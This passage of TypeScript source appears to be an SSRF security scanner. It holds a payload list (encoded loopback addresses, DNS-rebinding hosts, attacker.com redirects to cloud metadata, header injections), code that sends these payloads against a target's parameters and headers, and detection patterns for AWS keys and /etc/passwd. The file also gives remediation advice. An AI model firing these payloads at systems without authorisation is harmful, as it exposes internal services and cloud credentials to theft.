  { id: 'BYPASS-URL-012', payload: 'http://0177.0.0.1', category: 'bypass', subcategory: 'octal-first', targetHost: '127.0.0.1', description: 'Octal first octet', severity: 'high', bypassTechnique: 'octal-octet', expectedBehavior: 'Octal parse' },
  { id: 'BYPASS-URL-013', payload: 'http://0x7f000001', category: 'bypass', subcategory: 'decimal-hex', targetHost: '127.0.0.1', description: 'Single hex value', severity: 'high', bypassTechnique: 'single-value', expectedBehavior: 'Parse as IP' },
  { id: 'BYPASS-URL-014', payload: 'http://2130706433', category: 'bypass', subcategory: 'decimal-ip', targetHost: '127.0.0.1', description: 'Decimal IP', severity: 'high', bypassTechnique: 'decimal-ip', expectedBehavior: 'Decimal to IP' },
  { id: 'BYPASS-URL-015', payload: 'http://0', category: 'bypass', subcategory: 'zero-ip', targetHost: '127.0.0.1', description: 'Zero resolves to 0.0.0.0', severity: 'high', bypassTechnique: 'zero-resolve', expectedBehavior: 'Local bind' },
  { id: 'BYPASS-URL-016', payload: 'http://0.0.0.0', category: 'bypass', subcategory: 'all-zero', targetHost: '0.0.0.0', description: 'All zeros', severity: 'high', bypassTechnique: 'all-zero', expectedBehavior: 'Any interface' },
  { id: 'BYPASS-URL-017', payload: 'http://local.dev@127.0.0.1#', category: 'bypass', subcategory: 'auth-fragment', targetHost: '127.0.0.1', description: 'Auth + fragment', severity: 'high', bypassTechnique: 'combined', expectedBehavior: 'Combined bypass' },
  { id: 'BYPASS-URL-018', payload: 'http://127.0.0.1:.80', category: 'bypass', subcategory: 'colon-port', targetHost: '127.0.0.1', targetPort: 80, description: 'Colon before port', severity: 'high', bypassTechnique: 'port-obfuscation', expectedBehavior: 'Port 80' },
  { id: 'BYPASS-URL-019', payload: 'http://127.0.0.1 \t :80', category: 'bypass', subcategory: 'whitespace-port', targetHost: '127.0.0.1', targetPort: 80, description: 'Whitespace before port', severity: 'high', bypassTechnique: 'whitespace-port', expectedBehavior: 'Ignore whitespace' },
  { id: 'BYPASS-URL-020', payload: 'http://127.0.0.1\n:80', category: 'bypass', subcategory: 'newline-port', targetHost: '127.0.0.1', targetPort: 80, description: 'Newline before port', severity: 'high', bypassTechnique: 'newline-port', expectedBehavior: 'Newline ignore' },

  // DNS rebinding simulation payloads
  { id: 'DNSR-001', payload: 'http://127.0.0.1.nip.io', category: 'dns-rebinding', subcategory: 'nip-io', targetHost: '127.0.0.1', description: 'nip.io wildcard DNS', severity: 'high', bypassTechnique: 'wildcard-dns', expectedBehavior: 'Resolve to 127.0.0.1' },
  { id: 'DNSR-002', payload: 'http://127.0.0.1.sslip.io', category: 'dns-rebinding', subcategory: 'sslip-io', targetHost: '127.0.0.1', description: 'sslip.io wildcard', severity: 'high', bypassTechnique: 'wildcard-dns', expectedBehavior: 'Resolve to 127.0.0.1' },
  { id: 'DNSR-003', payload: 'http://127.0.0.1.xip.io', category: 'dns-rebinding', subcategory: 'xip-io', targetHost: '127.0.0.1', description: 'xip.io wildcard', severity: 'high', bypassTechnique: 'wildcard-dns', expectedBehavior: 'Resolve to 127.0.0.1' },
  { id: 'DNSR-004', payload: 'http://vcap.me', category: 'dns-rebinding', subcategory: 'vcap-me', targetHost: '127.0.0.1', description: 'vcap.me echo', severity: 'medium', bypassTechnique: 'echo-dns', expectedBehavior: 'Echo request IP' },
  { id: 'DNSR-005', payload: 'http://localtest.me', category: 'dns-rebinding', subcategory: 'localtest-me', targetHost: '127.0.0.1', description: 'localtest.me', severity: 'medium', bypassTechnique: 'echo-dns', expectedBehavior: 'Local test domain' },
  { id: 'DNSR-006', payload: 'http://169.254.169.254.nip.io', category: 'dns-rebinding', subcategory: 'nip-meta', targetHost: '169.254.169.254', description: 'nip.io AWS meta', severity: 'critical', bypassTechnique: 'wildcard-dns', expectedBehavior: 'AWS metadata' },
  { id: 'DNSR-007', payload: 'http://169.254.169.254.sslip.io', category: 'dns-rebinding', subcategory: 'sslip-meta', targetHost: '169.254.169.254', description: 'sslip.io AWS meta', severity: 'critical', bypassTechnique: 'wildcard-dns', expectedBehavior: 'AWS metadata' },

  // Redirect-based SSRF
  { id: 'REDIR-001', payload: 'http://attacker.com/redirect?url=http://127.0.0.1', category: 'redirect', subcategory: 'open-redirect', targetHost: '127.0.0.1', description: 'Open redirect chain', severity: 'critical', bypassTechnique: 'redirect-chain', expectedBehavior: 'Follow redirect' },
  { id: 'REDIR-002', payload: 'http://attacker.com/302?to=http://127.0.0.1:8080', category: 'redirect', subcategory: '302-redirect', targetHost: '127.0.0.1', targetPort: 8080, description: '302 redirect', severity: 'critical', bypassTechnique: 'redirect-chain', expectedBehavior: 'Follow 302' },
  { id: 'REDIR-003', payload: 'http://attacker.com/301?loc=http://169.254.169.254', category: 'redirect', subcategory: '301-redirect', targetHost: '169.254.169.254', description: '301 to metadata', severity: 'critical', bypassTechnique: 'redirect-chain', expectedBehavior: 'Follow 301' },
  { id: 'REDIR-004', payload: 'http://attacker.com?next=http://127.0.0.1', category: 'redirect', subcategory: 'param-redirect', targetHost: '127.0.0.1', description: 'Param-based redirect', severity: 'high', bypassTechnique: 'param-redirect', expectedBehavior: 'Redirect via param' },

  // ==========================================================================
  // HEADER-BASED SSRF
  // ==========================================================================
  
  { id: 'HDR-HOST-001', payload: '127.0.0.1', category: 'header-based', subcategory: 'host-header', targetHost: '127.0.0.1', description: 'Host header injection', severity: 'critical', bypassTechnique: 'header-injection', expectedBehavior: 'Virtual host routing' },
  { id: 'HDR-HOST-002', payload: 'localhost', category: 'header-based', subcategory: 'host-localhost', targetHost: 'localhost', description: 'Host header localhost', severity: 'critical', bypassTechnique: 'header-injection', expectedBehavior: 'Route to localhost' },
  { id: 'HDR-XFF-001', payload: '127.0.0.1', category: 'header-based', subcategory: 'x-forwarded-for', targetHost: '127.0.0.1', description: 'X-Forwarded-For injection', severity: 'high', bypassTechnique: 'header-injection', expectedBehavior: 'Trust XFF' },
  { id: 'HDR-XFF-002', payload: 'http://127.0.0.1', category: 'header-based', subcategory: 'xff-url', targetHost: '127.0.0.1', description: 'XFF with URL', severity: 'high', bypassTechnique: 'header-injection', expectedBehavior: 'Parse XFF as URL' },
  { id: 'HDR-XRH-001', payload: '127.0.0.1', category: 'header-based', subcategory: 'x-real-ip', targetHost: '127.0.0.1', description: 'X-Real-IP injection', severity: 'high', bypassTechnique: 'header-injection', expectedBehavior: 'Trust XRI' },
  { id: 'HDR-XRH-002', payload: '169.254.169.254', category: 'header-based', subcategory: 'xri-meta', targetHost: '169.254.169.254', description: 'XRI to metadata', severity: 'critical', bypassTechnique: 'header-injection', expectedBehavior: 'Access metadata' },
  { id: 'HDR-LINK-001', payload: '<http://127.0.0.1>; rel="canonical"', category: 'header-based', subcategory: 'link-header', targetHost: '127.0.0.1', description: 'Link header injection', severity: 'medium', bypassTechnique: 'header-injection', expectedBehavior: 'Fetch link href' },
  { id: 'HDR-ORIGIN-001', payload: 'http://127.0.0.1', category: 'header-based', subcategory: 'origin-header', targetHost: '127.0.0.1', description: 'Origin header injection', severity: 'medium', bypassTechnique: 'header-injection', expectedBehavior: 'CORS trust origin' },
  { id: 'HDR-REFERER-001', payload: 'http://127.0.0.1/admin', category: 'header-based', subcategory: 'referer-header', targetHost: '127.0.0.1', description: 'Referer header injection', severity: 'medium', bypassTechnique: 'header-injection', expectedBehavior: 'Follow referer' },
  { id: 'HDR-CUSTOM-001', payload: 'http://169.254.169.254', category: 'header-based', subcategory: 'custom-url-header', targetHost: '169.254.169.254', description: 'Custom URL header', severity: 'high', bypassTechnique: 'header-injection', expectedBehavior: 'Fetch custom header URL' },
];

// ============================================================================
// SSRF Scanner Class
// ============================================================================

class SSRFScanner {
  private timeout: number;

  constructor(timeout: number = 15000) {
    this.timeout = timeout;
  }

  /**
   * Main scan method
   */
  async scan(request: ScanRequest): Promise<ScanResult> {
    const startTime = Date.now();
    const vulnerabilities: Vulnerability[] = [];
    const internalServicesFound: string[] = [];
    
    try {
      const url = new URL(request.target);
      const paramsToTest = this.extractParameters(url, request.params);
      let testedPayloads = 0;

      // Test each parameter
      for (const param of paramsToTest) {
        const relevantPayloads = this.selectRelevantPayloads(param.name, request.scanTypes);
        
        for (const payload of relevantPayloads) {
          testedPayloads++;
          
          try {
            const result = await this.testParameter(url, param, payload, request);
            if (result) {
              vulnerabilities.push(result);
              if (result.targetAccessed && !internalServicesFound.includes(result.targetAccessed)) {
                internalServicesFound.push(result.targetAccessed);
              }
              
              if (result.severity === 'critical' && result.confidence > 0.85) {
                break;
              }
            }
          } catch (error) {
            continue;
          }
        }
      }

      // Test header-based SSRF
      const headerResults = await this.testHeaders(url, request);
      vulnerabilities.push(...headerResults);

      return {
        success: true,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities,
        summary: this.calculateSummary(vulnerabilities),
        scannedParameters: paramsToTest.length,
        testedPayloads,
        internalServicesFound
      };
    } catch (error) {
      return {
        success: false,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities: [],
        summary: { totalVulns: 0, critical: 0, high: 0, medium: 0, low: 0, info: 0 },
        scannedParameters: 0,
        testedPayloads: 0,
        internalServicesFound: [],
        error: error instanceof Error ? error.message : 'Unknown error'
      };
    }
  }

  /**
   * Extract parameters from URL
   */
  private extractParameters(
    url: URL,
    customParams?: Record<string, string>
  ): Array<{ name: string; value: string }> {
    const params: Array<{ name: string; value: string }> = [];
    
    url.searchParams.forEach((value, name) => {
      params.push({ name, value });
    });
    
    if (customParams) {
      Object.entries(customParams).forEach(([name, value]) => {
        params.push({ name, value });
      });
    }
    
    return params;
  }

  /**
   * Select relevant payloads based on scan types
   */
  private selectRelevantPayloads(
    paramName: string,
    scanTypes?: string[]
  ): SsrfPayload[] {
    let payloads = SSRF_PAYLOADS;
    
    if (scanTypes && scanTypes.length > 0) {
      payloads = payloads.filter(p =>
        scanTypes.includes(p.category) ||
        scanTypes.some(t => p.category.includes(t))
      );
    }
    
    // Prioritize critical and high severity
    payloads.sort((a, b) => {
      const severityOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
      return (severityOrder[a.severity] || 5) - (severityOrder[b.severity] || 5);
    });
    
    return payloads.slice(0, 100);
  }

  /**
   * Test parameter with payload
   */
  private async testParameter(
    url: URL,
    param: { name: string; value: string },
    payload: SsrfPayload,
    request: ScanRequest
  ): Promise<Vulnerability | null> {
    const testUrl = new URL(url.toString());
    testUrl.searchParams.set(param.name, payload.payload);
    
    const response = await this.sendRequest(testUrl.toString(), request.method || 'GET');
    const analysis = this.analyzeResponse(response, payload);
    
    if (analysis.isVulnerable) {
      return {
        id: `ssrf-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
        type: 'ssrf',
        subtype: payload.category,
        parameter: param.name,
        payload: payload.payload,
        evidence: analysis.evidence,
        confidence: analysis.confidence,
        severity: payload.severity,
        targetAccessed: payload.targetHost,
        remediation: this.getRemediation(payload.category),
        requestUrl: testUrl.toString(),
        responseSnippet: response.body?.substring(0, 500) || ''
      };
    }
    
    return null;
  }

  /**
   * Test header-based SSRF
   */
  private async testHeaders(
    url: URL,
    request: ScanRequest
  ): Promise<Vulnerability[]> {
    const vulns: Vulnerability[] = [];
    const headerPayloads = SSRF_PAYLOADS.filter(p => p.category === 'header-based');
    
    const headerTests = [
      { name: 'Host', payloads: headerPayloads.filter(p => p.subcategory.includes('host')) },
      { name: 'X-Forwarded-For', payloads: headerPayloads.filter(p => p.subcategory.includes('xff')) },
      { name: 'X-Real-IP', payloads: headerPayloads.filter(p => p.subcategory.includes('xri')) },
      { name: 'Referer', payloads: headerPayloads.filter(p => p.subcategory.includes('referer')).slice(0, 2) },
    ];
    
    for (const test of headerTests) {
      for (const payload of test.payloads.slice(0, 3)) {
        try {
          const response = await this.sendRequest(
            url.toString(),
            'GET',
            { [test.name]: payload.payload }
          );
          
          // Check for signs of SSRF success
          const body = response.body || '';
          if (this.hasInternalContent(body)) {
            vulns.push({
              id: `ssrf-hdr-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
              type: 'ssrf_header',
              subtype: 'header_injection',
              parameter: test.name,
              payload: payload.payload,
              evidence: 'Possible internal content accessed via header',
              confidence: 0.65,
              severity: payload.severity,
              targetAccessed: payload.targetHost,
              remediation: 'Do not trust client-supplied headers for routing decisions.',
              requestUrl: url.toString(),
              responseSnippet: body.substring(0, 500)
            });
          }
        } catch (error) {
          continue;
        }
      }
    }
    
    return vulns;
  }

  /**
   * Send HTTP request
   */
  private async sendRequest(
    url: string,
    method: string = 'GET',
    customHeaders?: Record<string, string>
  ): Promise<{ status: number; headers: Headers; body?: string; timeMs: number }> {
    const controller = new AbortController();
    const timeoutId = setTimeout(() => controller.abort(), this.timeout);
    const startTime = Date.now();
    
    try {
      const headers: Record<string, string> = {
        'Accept': '*/*',
        'User-Agent': 'SecurityAudit/1.0 SSRF-Scanner',
        ...customHeaders
      };
      
      const response = await fetch(url, {
        method,
        headers,
        signal: controller.signal,
        redirect: 'follow'
      });
      
      const body = await response.text();
      clearTimeout(timeoutId);
      
      return {
        status: response.status,
        headers: response.headers,
        body,
        timeMs: Date.now() - startTime
      };
    } catch (error) {
      clearTimeout(timeoutId);
      throw error;
    }
  }

  /**
   * Analyze response for SSRF indicators
   */
  private analyzeResponse(
    response: { status: number; headers: Headers; body?: string; timeMs: number },
    payload: SsrfPayload
  ): { isVulnerable: boolean; evidence: string; confidence: number } {
    const body = response.body || '';
    
    // Check for cloud metadata patterns
    const awsPatterns = [
      /ami-\w+/i,
      /i-[a-f0-9]+/i,
      /AIDAPFN[A-Z0-9]*/i,
      /ASIA[A-Z0-9]{16}/i,
      /"availabilityZone"/i,
      /"instanceId"/i,
      /"privateIp"/i,
      /"code"/i,
      /"lastUpdated"/i,
      /"region"/i,
    ];
    
    for (const pattern of awsPatterns) {
      if (pattern.test(body)) {
        return {
          isVulnerable: true,
          evidence: `AWS metadata detected: ${body.match(pattern)?.[0]?.substring(0, 50)}`,
          confidence: 0.95
        };
      }
    }
    
    // GCP metadata patterns
    const gcpPatterns = [
      /\d{12}/,  // Project numbers
      /projects\/\d+/,  // Project paths
      /service-account/,
      /access_token/,
    ];
    
    for (const pattern of gcpPatterns) {
      if (pattern.test(body) && payload.targetHost.includes('metadata')) {
        return {
          isVulnerable: true,
          evidence: `Cloud metadata pattern found`,
          confidence: 0.9
        };
      }
    }
    
    // Azure metadata patterns
    if (body.includes('"name"') && body.includes('"location"') && body.includes('"subscriptionId"')) {
      return {
        isVulnerable: true,
        evidence: 'Azure metadata format detected',
        confidence: 0.9
      };
    }
    
    // File content patterns
    const filePatterns = [
      /root:.*:\/bin\/bash/,  // /etc/passwd format
      /127\.0\.0\.1\s+localhost/,  // /etc/hosts
      /nameserver/,  // resolv.conf
      /PATH=/,  // Environment variable
      /BOOT.INI/,  // Windows boot.ini
      /\[fonts\]/,  // Windows win.ini section header
    ];
    
    for (const pattern of filePatterns) {
      if (pattern.test(body)) {
        return {
          isVulnerable: true,
          evidence: `File content pattern: ${body.match(pattern)?.[0]?.substring(0, 50)}`,
          confidence: 0.92
        };
      }
    }
    
    // Service-specific responses
    if (payload.targetPort === 6379 && (body.includes('redis_version') || body.includes('# Server'))) {
      return {
        isVulnerable: true,
        evidence: 'Redis service response detected',
        confidence: 0.95
      };
    }
    
    if (payload.targetPort === 3306 && (body.includes('mysql') || body.includes('5.'))) {
      return {
        isVulnerable: true,
        evidence: 'MySQL-like response detected',
        confidence: 0.9
      };
    }
    
    if (payload.targetPort === 9200 && (body.includes('cluster_name') || body.includes('"name"'))) {
      return {
        isVulnerable: true,
        evidence: 'Elasticsearch response detected',
        confidence: 0.9
      };
    }
    
    // Timing analysis for blind SSRF
    if (response.timeMs > 8000) {
      return {
        isVulnerable: true,
        evidence: `Slow response (${response.timeMs}ms) suggests internal connection attempt`,
        confidence: 0.55
      };
    }
    
    // Status code analysis
    if (response.status === 200 && payload.category !== 'header-based') {
      // Successful request to potentially sensitive target
      if (body.length > 50 && !body.toLowerCase().includes('error')) {
        return {
          isVulnerable: true,
          evidence: `Successful response (200 OK) with ${body.length} bytes`,
          confidence: 0.6
        };
      }
    }
    
    // Redirect following indicates potential SSRF
    if ([301, 302, 303, 307, 308].includes(response.status)) {
      const location = response.headers.get('location');
      if (location && (location.includes('127.0.0.1') || location.includes('localhost') || location.includes('169.254'))) {
        return {
          isVulnerable: true,
          evidence: `Redirect to internal address: ${location}`,
          confidence: 0.85
        };
      }
    }
    
    return { isVulnerable: false, evidence: '', confidence: 0 };
  }

  /**
   * Check for internal content indicators
   */
  private hasInternalContent(body: string): boolean {
    const internalIndicators = [
      /localhost/i,
      /127\.0\.0\.1/i,
      /10\.\d+\.\d+\.\d+/,
      /172\.(1[6-9]|2\d|3[01])\.\d+\.\d+/,
      /192\.168\.\d+\.\d+/,
      /internal/i,
      /admin/i,
      /dashboard/i,
      /management/i,
    ];
    
    return internalIndicators.some(p => p.test(body));
  }

  /**
   * Calculate summary statistics
   */
  private calculateSummary(vulnerabilities: Vulnerability[]): ScanResult['summary'] {
    return {
      totalVulns: vulnerabilities.length,
      critical: vulnerabilities.filter(v => v.severity === 'critical').length,
      high: vulnerabilities.filter(v => v.severity === 'high').length,
      medium: vulnerabilities.filter(v => v.severity === 'medium').length,
      low: vulnerabilities.filter(v => v.severity === 'low').length,
      info: vulnerabilities.filter(v => v.severity === 'info').length
    };
  }

  /**
   * Get remediation advice
   */
  private getRemediation(category: string): string {
    const remediations: Record<string, string> = {
      'localhost': 'Block requests to localhost/private IPs. Use allowlists for allowed domains/IPs.',
      'loopback': 'Implement IP validation to reject loopback addresses. Use proper URL parsing libraries.',
      'ipv6-loopback': 'Block IPv6 loopback (::1) and unspecified (::) addresses.',
      'private-network': 'Block RFC 1918 private ranges (10.x, 172.16-31.x, 192.168.x). Use network-level filtering.',
      'cloud-metadata': 'Block access to link-local (169.254.x.x) and cloud metadata endpoints at network level.',
      'protocol-smuggling': 'Allow only http/https protocols. Block file://, gopher://, dict:// and other dangerous schemes.',
      'bypass': 'Use strict URL validation. Normalize URLs before processing. Implement defense-in-depth.',
      'dns-rebinding': 'Implement DNS pinning. Resolve DNS once and use the resolved IP for all checks.',
      'redirect': 'Disable automatic redirect following for user-supplied URLs. Validate final destination.',
      'header-based': 'Never use client-supplied headers for routing decisions. Strip untrusted headers.'
    };
    
    return remediations[category] || 'Implement SSRF protection: validate URLs, use allowlists, block internal IPs, disable redirects.';
  }

  /**
   * Get payload stats
   */
  getPayloadStats(): { total: number; byCategory: Record<string, number> } {
    const byCategory: Record<string, number> = {};
    for (const payload of SSRF_PAYLOADS) {
      byCategory[payload.category] = (byCategory[payload.category] || 0) + 1;
    }
    return { total: SSRF_PAYLOADS.length, byCategory };
  }

  /**
   * Get available scan types
   */
  getScanTypes(): string[] {
    return [...new Set(SSRF_PAYLOADS.map(p => p.category))];
  }
}

// ============================================================================
// HTTP API Server
// ============================================================================

const scanner = new SSRFScanner();

console.log('[SSRF Scanner] Starting server on port 3042...');
console.log(`[SSRF Scanner] Total payloads loaded: ${scanner.getPayloadStats().total}`);

serve({
  port: 3042,
  fetch(req: Request): Response {
    const url = new URL(req.url);
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type, Authorization',
      'Content-Type': 'application/json'
    };

    if (req.method === 'OPTIONS') {
      return new Response(null, { status: 204, headers: corsHeaders });
    }

    if (url.pathname === '/health') {
      return Response.json({
        status: 'ok',
        service: 'ssrf-scanner',
        version: '1.0.0',
        payloadCount: scanner.getPayloadStats().total,
        timestamp: new Date().toISOString()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/stats') {
      return Response.json({
        success: true,
        data: scanner.getPayloadStats()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/types') {
      return Response.json({
        success: true,
        data: scanner.getScanTypes()
      }, { headers: corsHeaders });
    }

    if (url.pathname === '/api/scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        console.log(`[SSRF Scanner] Starting scan: ${body.target}`);
        
        const result = await scanner.scan(body);
        
        console.log(`[SSRF Scanner] Scan complete: ${result.vulnerabilities.length} vulnerabilities found`);
        
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    // Quick scan - focus on critical targets
    if (url.pathname === '/api/quick-scan' && req.method === 'POST') {
      return req.json().then(async (body: ScanRequest) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: 'Target URL is required'
          }, { status: 400, headers: corsHeaders });
        }

        body.scanTypes = ['cloud-metadata', 'localhost', 'loopback'];
        
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: 'Invalid JSON body'
        }, { status: 400, headers: corsHeaders });
      });
    }

    return Response.json({
      success: false,
      error: 'Endpoint not found',
      availableEndpoints: ['/health', '/api/stats', '/api/types', '/api/scan', '/api/quick-scan']
    }, { status: 404, headers: corsHeaders });
  }
});

console.log('[SSRF Scanner] Server ready at http://localhost:3042');
